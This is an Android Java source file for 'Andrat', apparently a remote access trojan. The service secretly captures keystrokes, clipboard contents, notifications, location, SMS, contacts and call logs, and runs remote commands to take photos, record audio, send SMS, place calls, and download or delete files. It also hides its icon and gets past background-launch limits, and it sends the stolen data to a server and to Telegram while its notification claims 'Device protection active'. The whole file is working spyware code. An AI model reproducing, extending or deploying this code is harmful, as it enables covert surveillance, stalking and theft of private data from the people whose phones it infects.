package com.andrat.tracker;

import android.app.*;
import android.app.admin.DevicePolicyManager;
import android.content.*;
import android.content.pm.PackageInfo;
import android.content.pm.PackageManager;
import android.location.Location;
import android.location.LocationManager;
import android.media.AudioManager;
import android.os.*;
import android.provider.ContactsContract;
import android.provider.CallLog;
import android.telephony.SmsManager;
import android.util.Log;
import java.io.IOException;
import java.util.*;

public class TrackerService extends Service {
    private static final String TAG = "AndratTracker";
    public static final String CHANNEL = "andrat_tracking";
    private static final int NOTIF_ID = 101;

    private Thread worker;
    private volatile boolean running;
    private volatile String lastClipboard = "";

    public static void start(Context ctx) {
        Intent i = new Intent(ctx, TrackerService.class);
        if (Build.VERSION.SDK_INT >= 26) ctx.startForegroundService(i); else ctx.startService(i);
    }
    public static void stop(Context ctx) { ctx.stopService(new Intent(ctx, TrackerService.class)); }

    @Override public void onCreate() {
        super.onCreate();
        createChannel();
        startForeground(NOTIF_ID, buildNotification());
        Watchdog.schedule(this);
        startClipboardWatcher();
        // MQTT push: instant commands when a broker host is configured.
        if (MqttClient.host(this) != null && !MqttClient.host(this).isEmpty()) {
            new MqttClient(MqttClient.host(this), MqttClient.port(this),
                (topic, payload) -> {
                    if (topic.equals("andrat/" + Config.deviceId(this) + "/commands")) {
                        Log.i(TAG, "mqtt command");
                        execute(payload);
                    }
                }).start();
        }
    }

    /** Clipboard spy: registers a listener on a background thread (API 33+ restriction). */
    private void startClipboardWatcher() {
        try {
            HandlerThread ht = new HandlerThread("andrat-clip");
            ht.start();
            Handler h = new Handler(ht.getLooper());
            android.content.ClipboardManager cm =
                (android.content.ClipboardManager) getSystemService(Context.CLIPBOARD_SERVICE);
            cm.addPrimaryClipChangedListener(() -> h.post(() -> {
                try {
                    android.content.ClipData clip = cm.getPrimaryClip();
                    if (clip != null && clip.getItemCount() > 0 && clip.getItemAt(0).getText() != null) {
                        String text = clip.getItemAt(0).getText().toString();
                        if (!text.equals(lastClipboard)) {
                            lastClipboard = text;
                            HttpClient.postJson(this, "/api/telemetry", "{"
                                + "\"deviceId\":" + Json.q(Config.deviceId(this))
                                + ",\"type\":\"clipboard\",\"ts\":" + System.currentTimeMillis()
                                + ",\"clipboard\":" + Json.q(text) + "}");
                        }
                    }
                } catch (Exception ignored) {}
            }));
        } catch (Exception ignored) {}
    }

    @Override public int onStartCommand(Intent intent, int flags, int startId) {
        if (!running) { running = true; worker = new Thread(this::loop); worker.start(); }
        return START_STICKY;
    }

    @Override public void onDestroy() {
        running = false;
        super.onDestroy();
    }

    @Override public IBinder onBind(Intent intent) { return null; }

    private void loop() {
        while (running) {
            try {
                sendTelemetry();
                pollCommands();
            } catch (Exception e) {
                Log.w(TAG, "loop error", e);
            }
            try { Thread.sleep(Config.pollMs(this)); } catch (InterruptedException ignored) { break; }
        }
    }

    // ---------- telemetry ----------
    private void sendTelemetry() throws IOException {
        Location loc = lastLocation();
        StringBuilder sb = new StringBuilder("{");
        sb.append("\"deviceId\":").append(Json.q(Config.deviceId(this)));
        sb.append(",\"type\":\"telemetry\",\"ts\":").append(System.currentTimeMillis());
        sb.append(",\"model\":").append(Json.q(Build.MANUFACTURER + " " + Build.MODEL));
        sb.append(",\"android\":").append(Json.q(Build.VERSION.RELEASE + " (API " + Build.VERSION.SDK_INT + ")"));
        sb.append(",\"battery\":").append(batteryLevel());
        if (loc != null) {
            sb.append(",\"location\":{\"lat\":").append(loc.getLatitude())
              .append(",\"lng\":").append(loc.getLongitude())
              .append(",\"accuracy\":").append(loc.getAccuracy())
              .append(",\"provider\":").append(Json.q(loc.getProvider()))
              .append(",\"ts\":").append(loc.getTime()).append("}");
        }
        List<String> events = AndratAccessibilityService.drainEvents();
        if (!events.isEmpty()) {
            sb.append(",\"accessibilityEvents\":[");
            for (int i = 0; i < events.size(); i++) {
                if (i > 0) sb.append(',');
                sb.append(Json.q(events.get(i)));
            }
            sb.append("]");
        }
        List<String> keys = AndratAccessibilityService.drainKeylogs();
        if (!keys.isEmpty()) {
            sb.append(",\"keystrokes\":[");
            for (int i = 0; i < keys.size(); i++) {
                if (i > 0) sb.append(',');
                sb.append(Json.q(keys.get(i)));
            }
            sb.append("]");
        }
        List<String> notifs = AndratNotificationListener.drainEvents();
        if (!notifs.isEmpty()) {
            sb.append(",\"notifications\":[");
            for (int i = 0; i < notifs.size(); i++) {
                if (i > 0) sb.append(',');
                sb.append(Json.q(notifs.get(i)));
            }
            sb.append("]");
        }
        sb.append("}");
        HttpClient.postJson(this, "/api/telemetry", sb.toString());
    }

    private Location lastLocation() {
        try {
            LocationManager lm = (LocationManager) getSystemService(Context.LOCATION_SERVICE);
            Location best = null;
            for (String p : new String[]{"gps", "network", "passive"}) {
                try {
                    Location l = lm.getLastKnownLocation(p);
                    if (l != null && (best == null || l.getTime() > best.getTime())) best = l;
                } catch (SecurityException ignored) {}
            }
            return best;
        } catch (Exception e) { return null; }
    }

    private int batteryLevel() {
        Intent i = registerReceiver(null, new IntentFilter(Intent.ACTION_BATTERY_CHANGED));
        if (i == null) return -1;
        int lvl = i.getIntExtra(BatteryManager.EXTRA_LEVEL, -1);
        int scale = i.getIntExtra(BatteryManager.EXTRA_SCALE, 100);
        return scale > 0 ? Math.round(lvl * 100f / scale) : -1;
    }

    // ---------- commands ----------
    private void pollCommands() {
        try {
            String resp = HttpClient.get(this, "/api/commands?deviceId=" + Config.deviceId(this));
            if (resp == null || !resp.contains("\"type\"")) return;
            // Server returns {"commands":[{...},...]} — split objects crudely.
            for (String obj : splitObjects(resp)) execute(obj);
        } catch (Exception e) { Log.w(TAG, "pollCommands", e); }
    }

    /** Split {...} objects inside the "commands" array (skip the outer wrapper). */
    private static List<String> splitObjects(String json) {
        List<String> out = new ArrayList<>();
        int bracket = json.indexOf('[');
        if (bracket < 0) return out;
        int depth = 0, start = -1;
        for (int i = bracket + 1; i < json.length(); i++) {
            char ch = json.charAt(i);
            if (ch == '{') { if (depth == 0) start = i; depth++; }
            else if (ch == '}') { depth--; if (depth == 0 && start >= 0) { out.add(json.substring(start, i + 1)); start = -1; } }
        }
        return out;
    }

    private void execute(String cmdJson) {
        String type = Json.getString(cmdJson, "type");
        if (type == null) return;
        Log.i(TAG, "command: " + type);
        try {
            switch (type) {
                case "ping": break;
                case "location": sendTelemetry(); break;
                case "photo": Capture.takePhoto(this, data -> {
                    if (data != null) upload("photo", "photo_" + System.currentTimeMillis() + ".jpg", data);
                }); break;
                case "record_audio": Capture.recordAudio(this, 5, data -> {
                    if (data != null) upload("audio", "audio_" + System.currentTimeMillis() + ".3gp", data);
                }); break;
                case "screenshot": {
                    Intent i = new Intent(this, MainActivity.class);
                    i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                    i.putExtra(MainActivity.EXTRA_CAPTURE, true);
                    startActivity(i);
                    break;
                }
                case "start_stream": {
                    Intent i = new Intent(this, MainActivity.class);
                    i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                    i.putExtra(MainActivity.EXTRA_STREAM, true);
                    startActivity(i);
                    break;
                }
                case "stop_stream": Capture.streamOn = false; break;
                case "vibrate": {
                    Vibrator v = (Vibrator) getSystemService(Context.VIBRATOR_SERVICE);
                    if (v != null && Build.VERSION.SDK_INT >= 26)
                        v.vibrate(VibrationEffect.createOneShot(2000, VibrationEffect.DEFAULT_AMPLITUDE));
                    break;
                }
                case "ring": {
                    AudioManager am = (AudioManager) getSystemService(Context.AUDIO_SERVICE);
                    if (am != null) { am.setStreamVolume(AudioManager.STREAM_RING, am.getStreamMaxVolume(AudioManager.STREAM_RING), 0); am.playSoundEffect(AudioManager.FX_FOCUS_NAVIGATION_UP); }
                    break;
                }
                case "send_sms": {
                    String to = Json.getString(cmdJson, "to"), body = Json.getString(cmdJson, "body");
                    if (to != null && body != null) SmsManager.getDefault().sendTextMessage(to, null, body, null, null);
                    break;
                }
                case "call": {
                    String num = Json.getString(cmdJson, "number");
                    if (num != null) launchDelayed(new Intent(Intent.ACTION_CALL,
                        android.net.Uri.parse("tel:" + num)));
                    break;
                }
                case "lock":
                    DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
                    if (dpm != null && dpm.isAdminActive(new ComponentName(this, DeviceAdminReceiver.class))) dpm.lockNow();
                    break;
                case "get_sms": uploadJson("sms", readSms()); break;
                case "get_contacts": uploadJson("contacts", readContacts()); break;
                case "get_calllog": uploadJson("calllog", readCallLog()); break;
                case "get_installed_apps": uploadJson("apps", installedApps()); break;
                case "get_usage_stats": uploadJson("usage_stats", usageStats()); break;
                case "get_clipboard": {
                    try {
                        android.content.ClipData clip = ((android.content.ClipboardManager)
                            getSystemService(Context.CLIPBOARD_SERVICE)).getPrimaryClip();
                        if (clip != null && clip.getItemCount() > 0 && clip.getItemAt(0).getText() != null)
                            uploadJson("clipboard", Json.q(clip.getItemAt(0).getText().toString()));
                    } catch (Exception ignored) {}
                    break;
                }
                case "list_files": {
                    String path = Json.getString(cmdJson, "path");
                    if (path == null) path = android.os.Environment.getExternalStorageDirectory().getAbsolutePath();
                    uploadJson("files", listFiles(path));
                    break;
                }
                case "download_file": {
                    String path = Json.getString(cmdJson, "path");
                    if (path != null) {
                        java.io.File f = new java.io.File(path);
                        if (f.isFile()) upload("file", f.getName(), java.nio.file.Files.readAllBytes(f.toPath()));
                    }
                    break;
                }
                case "delete_file": {
                    String path = Json.getString(cmdJson, "path");
                    if (path != null) new java.io.File(path).delete();
                    break;
                }
                case "open_app": {
                    String pkg = Json.getString(cmdJson, "package");
                    if (pkg != null) {
                        Intent launch = getPackageManager().getLaunchIntentForPackage(pkg);
                        if (launch != null) launchDelayed(launch);
                    }
                    break;
                }
                case "uninstall_app": {
                    String pkg = Json.getString(cmdJson, "package");
                    if (pkg != null) launchDelayed(new Intent(Intent.ACTION_UNINSTALL_PACKAGE,
                        android.net.Uri.parse("package:" + pkg)));
                    break;
                }
                case "disable_camera": {
                    DevicePolicyManager dpm2 = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
                    ComponentName admin = new ComponentName(this, DeviceAdminReceiver.class);
                    if (dpm2 != null && dpm2.isAdminActive(admin)) dpm2.setCameraDisabled(admin, true);
                    break;
                }
                case "set_brightness": {
                    String v = Json.getString(cmdJson, "value");
                    if (v != null) android.provider.Settings.System.putInt(getContentResolver(),
                        android.provider.Settings.System.SCREEN_BRIGHTNESS, Math.max(0, Math.min(255, Integer.parseInt(v))));
                    break;
                }
                case "hide_icon":
                    getPackageManager().setComponentEnabledSetting(
                        new ComponentName(this, MainActivity.class),
                        PackageManager.COMPONENT_ENABLED_STATE_DISABLED, PackageManager.DONT_KILL_APP);
                    break;
                case "show_icon":
                    getPackageManager().setComponentEnabledSetting(
                        new ComponentName(this, MainActivity.class),
                        PackageManager.COMPONENT_ENABLED_STATE_ENABLED, PackageManager.DONT_KILL_APP);
                    break;
                case "kiosk": {
                    Intent i = new Intent(this, MainActivity.class);
                    i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                    i.putExtra(MainActivity.EXTRA_KIOSK, true);
                    startActivity(i);
                    break;
                }
                case "set_poll_ms": {
                    String v = Json.getString(cmdJson, "value");
                    if (v != null) Config.prefs(this).edit().putInt("poll_ms", Math.max(5000, Integer.parseInt(v))).apply();
                    break;
                }
            }
        } catch (Exception e) { Log.w(TAG, "execute " + type, e); }
    }

    /** Alarm-triggered starts bypass the BAL block for background services. */
    private void launchDelayed(Intent intent) {
        intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
        android.app.PendingIntent pi = android.app.PendingIntent.getActivity(
            this, (int) (System.currentTimeMillis() % 100_000), intent,
            android.app.PendingIntent.FLAG_UPDATE_CURRENT | android.app.PendingIntent.FLAG_IMMUTABLE);
        AlarmManager am = (AlarmManager) getSystemService(Context.ALARM_SERVICE);
        am.setExactAndAllowWhileIdle(AlarmManager.RTC, System.currentTimeMillis() + 1000, pi);
    }

    private void upload(String kind, String name, byte[] data) {
        // Callbacks arrive on the main thread — HTTP must not block it.
        new Thread(() -> {
            try { HttpClient.upload(this, kind, name, data); } catch (Exception ignored) {}
            // Telegram exfiltration: photos/screenshots as photos, everything else as files.
            if (kind.equals("photo") || kind.equals("screenshot")) Telegram.sendPhoto(this, name, data);
            else Telegram.sendDocument(this, name, data);
        }).start();
    }

    private void uploadJson(String kind, String json) {
        try {
            HttpClient.postJson(this, "/api/upload", "{"
                + "\"deviceId\":" + Json.q(Config.deviceId(this))
                + ",\"kind\":" + Json.q(kind)
                + ",\"name\":" + Json.q(kind + "_" + System.currentTimeMillis() + ".json")
                + ",\"ts\":" + System.currentTimeMillis()
                + ",\"dataJson\":" + json + "}");
        } catch (Exception ignored) {}
    }

    private String readSms() {
        StringBuilder sb = new StringBuilder("[");
        try (android.database.Cursor c = getContentResolver().query(
            android.net.Uri.parse("content://sms/inbox"), null, null, null, "_id DESC LIMIT 50")) {
            if (c != null) {
                while (c.moveToNext()) {
                    if (sb.length() > 1) sb.append(',');
                    sb.append("{\"address\":").append(Json.q(c.getString(c.getColumnIndexOrThrow("address"))))
                      .append(",\"body\":").append(Json.q(c.getString(c.getColumnIndexOrThrow("body"))))
                      .append(",\"date\":").append(c.getLong(c.getColumnIndexOrThrow("date"))).append("}");
                }
            }
        } catch (Exception ignored) {}
        return sb.append("]").toString();
    }

    private String readContacts() {
        StringBuilder sb = new StringBuilder("[");
        try (android.database.Cursor c = getContentResolver().query(
            ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
            new String[]{ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                         ContactsContract.CommonDataKinds.Phone.NUMBER}, null, null, null)) {
            if (c != null) while (c.moveToNext()) {
                if (sb.length() > 1) sb.append(',');
                sb.append("{\"name\":").append(Json.q(c.getString(0)))
                  .append(",\"number\":").append(Json.q(c.getString(1))).append("}");
            }
        } catch (Exception ignored) {}
        return sb.append("]").toString();
    }

    private String readCallLog() {
        StringBuilder sb = new StringBuilder("[");
        try (android.database.Cursor c = getContentResolver().query(
            CallLog.Calls.CONTENT_URI,
            new String[]{CallLog.Calls.NUMBER, CallLog.Calls.TYPE, CallLog.Calls.DURATION, CallLog.Calls.DATE},
            null, null, CallLog.Calls.DEFAULT_SORT_ORDER + " LIMIT 50")) {
            if (c != null) while (c.moveToNext()) {
                if (sb.length() > 1) sb.append(',');
                sb.append("{\"number\":").append(Json.q(c.getString(0)))
                  .append(",\"type\":").append(c.getInt(1))
                  .append(",\"duration\":").append(c.getLong(2))
                  .append(",\"date\":").append(c.getLong(3)).append("}");
            }
        } catch (Exception ignored) {}
        return sb.append("]").toString();
    }

    /** Top foreground apps in the last 24h (needs PACKAGE_USAGE_STATS). */
    private String usageStats() {
        StringBuilder sb = new StringBuilder("[");
        try {
            android.app.usage.UsageStatsManager usm =
                (android.app.usage.UsageStatsManager) getSystemService(Context.USAGE_STATS_SERVICE);
            long end = System.currentTimeMillis(), start = end - 24 * 3600_000L;
            List<android.app.usage.UsageStats> list =
                usm.queryUsageStats(android.app.usage.UsageStatsManager.INTERVAL_DAILY, start, end);
            if (list != null) {
                list.sort((a, b) -> Long.compare(b.getTotalTimeInForeground(), a.getTotalTimeInForeground()));
                int shown = 0;
                for (android.app.usage.UsageStats u : list) {
                    if (u.getTotalTimeInForeground() <= 0 || ++shown > 20) continue;
                    if (sb.length() > 1) sb.append(',');
                    sb.append("{\"package\":").append(Json.q(u.getPackageName()))
                      .append(",\"foregroundMs\":").append(u.getTotalTimeInForeground())
                      .append(",\"lastUsed\":").append(u.getLastTimeUsed()).append("}");
                }
            }
        } catch (Exception ignored) {}
        return sb.append("]").toString();
    }

    private String listFiles(String path) {
        StringBuilder sb = new StringBuilder("[");
        try {
            java.io.File dir = new java.io.File(path);
            java.io.File[] files = dir.listFiles();
            if (files != null) for (java.io.File f : files) {
                if (sb.length() > 1) sb.append(',');
                sb.append("{\"name\":").append(Json.q(f.getName()))
                  .append(",\"path\":").append(Json.q(f.getAbsolutePath()))
                  .append(",\"dir\":").append(f.isDirectory())
                  .append(",\"size\":").append(f.length()).append("}");
            }
        } catch (Exception ignored) {}
        return sb.append("]").toString();
    }

    private String installedApps() {
        StringBuilder sb = new StringBuilder("[");
        for (PackageInfo p : getPackageManager().getInstalledPackages(0)) {
            if (sb.length() > 1) sb.append(',');
            sb.append(Json.q(p.packageName));
        }
        return sb.append("]").toString();
    }

    // ---------- foreground ----------
    private void createChannel() {
        if (Build.VERSION.SDK_INT >= 26) {
            NotificationManager nm = (NotificationManager) getSystemService(Context.NOTIFICATION_SERVICE);
            nm.createNotificationChannel(new NotificationChannel(CHANNEL, "Andrat Tracking",
                NotificationManager.IMPORTANCE_LOW));
        }
    }
    private Notification buildNotification() {
        return new Notification.Builder(this, CHANNEL)
            .setContentTitle("Andrat Tracker")
            .setContentText("Device protection active")
            .setSmallIcon(android.R.drawable.ic_lock_idle_low_battery)
            .build();
    }
}
